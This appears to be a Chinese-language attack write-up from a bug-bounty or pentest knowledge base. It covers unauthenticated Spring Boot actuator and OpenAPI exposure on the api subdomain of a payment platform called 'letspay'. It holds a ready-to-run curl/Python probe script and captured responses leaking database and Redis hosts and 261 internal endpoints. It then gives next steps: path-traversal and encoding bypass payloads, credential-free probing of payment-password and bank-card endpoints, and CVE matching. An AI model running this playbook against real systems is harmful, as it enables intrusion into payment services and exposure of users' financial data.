# letspay api 主机 /usernewapi 完全未鉴权 → actuator 明细 + OpenAPI 全量接口表

> 与 KB `letspay-actuator-html-suffix-token-filter-bypass-info-expose`（id 786）的关系：
> 786 打的是 **www 主站**，机制是"自研 token 过滤器放行静态后缀 → 追加 .html 才绕过"；
> 本条打的是 **api 子域**，`/usernewapi/*` 下**根本没有 token 过滤器**（health 不带后缀即 200），
> 且本条的核心增量是 **/v3/api-docs 全量 261 个接口清单**。两者互补，不是重复。

## 适用面 / 原理
支付平台的 api 子域把 `/usernewapi` 反代到 Spring Boot 后端（context-path 实为 `/backendUser`），
但网关/过滤器只对业务接口做校验，actuator 与 springdoc 端点整体裸奔。
anonymous 即可拿到：
- actuator health 明细（DB/Redis 主机与端口、库名、磁盘路径、邮件、运行时版本）
- `/v3/api-docs` 全量 OpenAPI（info.title 是内部工程名，servers 指向本主机）
- swagger-ui 内部规范（可能标 "DO NOT EXPOSE"，并带一个范围外 host:port）

价值：**后端管理面接口靶表**。拿到清单后可按"只读接口优先"做无凭据探测，
也可用 `../`、`//`、大小写、分号等变体利用已泄露的 `/usernewapi → /backendUser` 映射做路径规范化绕过。

## 复现命令
```bash
#!/bin/bash
# 用法: H=https://api.<tld> bash usernewapi_unauth_probe.sh
H="${H:?set H=https://api.<tld>}"
UA="${UA:-Mozilla/5.0}"
CURL="curl -sk --http1.1 --max-time 25 --noproxy '*' -H User-Agent:$UA"

probe(){ echo "=== $1 : $2"; $CURL -w '\n[HTTP %{http_code} | %{size_download}B | %{content_type}]\n' "$H$2"; echo; }

# 1) 零凭据基线：不带任何后缀，期望 200 + actuator 原生 JSON
probe health   /usernewapi/actuator/health
# 2) health 明细（.html 只是偶然命中，该主机随机子路径 .html 也返回同一 payload）
probe env      /usernewapi/actuator/env.html
probe wildcard /usernewapi/actuator/zzz_random_987.html
for e in info beans metrics mappings configprops health; do
  probe "actuator-$e" "/usernewapi/actuator/$e.html"
done
# 3) 全量接口清单 —— 最值钱的一步
probe api-docs /usernewapi/v3/api-docs
$CURL "$H/usernewapi/v3/api-docs" -o /tmp/api-docs.json
python3 - <<'PY'
import json
d=json.load(open('/tmp/api-docs.json'))
print('title =', d.get('info',{}).get('title'))
print('servers =', d.get('servers'))
print('paths =', len(d.get('paths',{})))
for p in sorted(d['paths']): print(' ', p)
PY
# 4) swagger-ui 与反代映射
probe swagger /usernewapi/swagger-ui/index.html
probe doc     /usernewapi/doc.html
```

## 判据
1. `/usernewapi/actuator/health` 在**无任何凭据、无后缀**时 200，
   Content-Type 为 `application/vnd.spring-boot.actuator.v3+json` 或 `application/json`，
   body 是 `{"status":"UP",...}` 原生结构而非 SPA 首页/业务信封。
2. health 明细里出现 `db.details.host`+`schema`、`redis.details.host`+`port`、`diskSpace.details.path`
   → 拓扑泄露成立（只算拓扑，不等于拿到库权限）。
3. `/usernewapi/v3/api-docs` 返回 200 + 数十万字节 JSON，
   `info.title` 是内部工程名、`servers[].url` 指向目标主机、`paths` 数量级上百且集中在前台某前缀
   → 接口清单泄露成立。
4. 随机子路径 `*.html` 也返回同一 health payload → 说明该前缀是整体放行，可批量扩到其它 actuator 端点。

## 本靶实测（2026-11-10，匿名零凭据）
```
GET /usernewapi/actuator/health
  -> 200  15B  application/vnd.spring-boot.actuator.v3+json  {"status":"UP"}

GET /usernewapi/actuator/env.html
  -> 200  604B application/json
     {"status":"UP","components":{
        "db":   {"details":{"database":"MySQL","host":"<db-host>:3306","schema":"<db>"}},
        "redis":{"details":{"host":"<redis-host>","port":16379}},
        "diskSpace":{"details":{"path":"/opt/<app>/"}}, ... }}

GET /usernewapi/actuator/zzz_random_987.html
  -> 200  604B  与上一步相同的 health payload（整体放行，非单点特例）

GET /usernewapi/v3/api-docs
  -> 200  242560B application/json  OpenAPI 3.0.3
     info.title = "项目骨架"   servers = [{"url":"https://<target>:443"}]
     paths = 261，全部 /backendUser/*
       /backendUser/account/*  /backendUser/bankcard/*
       /backendUser/common/uploadFile  /backendUser/platformPayPwd/*  ...

GET /usernewapi/swagger-ui/index.html
  -> 200  {"swagger":"2.0","info":{"title":"LetsPay Internal API",
            "description":"Internal service API - DO NOT EXPOSE"},
            "host":"<out-of-scope-host>:8080"}     # 该 host 未访问

GET /usernewapi/doc.html
  -> 404 {"status":404,"path":"/backendUser/doc.html"}   # 泄露 /usernewapi -> /backendUser 映射
```
未取得任何口令；swagger 里的范围外 host:port 不要去打。

## 拿到清单后怎么用
- 筛**只读**接口（list/get/query/select/info/page），逐个无凭据请求并留存回显；
- 敏感路径（uploadFile、*PayPwd*、bankcard、account）先做参数与路径变体，
  利用已泄露的 `/usernewapi -> /backendUser` 映射验证代理层是否只做字符串前缀匹配：
  `/usernewapi/../backendUser/...`、`//usernewapi/`、`/usernewapi%2f`、大小写、`;` 后缀；
- actuator 里的内网 host:port 只做单发连通性/握手探测，不跑字典；
- 版本号（Spring Boot/Tomcat/JDK）用于匹配已知 CVE。

## 失败常见原因
- 只测 `www` 主站 → 本漏洞在 `api.` 子域，先枚举子域；
- 路径写错成 `/actuator/health` → 必须带 `/usernewapi` 网关前缀；
- 请求携带 Authorization/Cookie → 命中已登录分支，掩盖未授权；
- 本机代理劫持 → `--noproxy '*'`；Cloudflare 403/挑战页与业务 JSON 分开判；
- 只试 `/v2/api-docs` → springdoc 用 `/v3/api-docs`，两个都要试。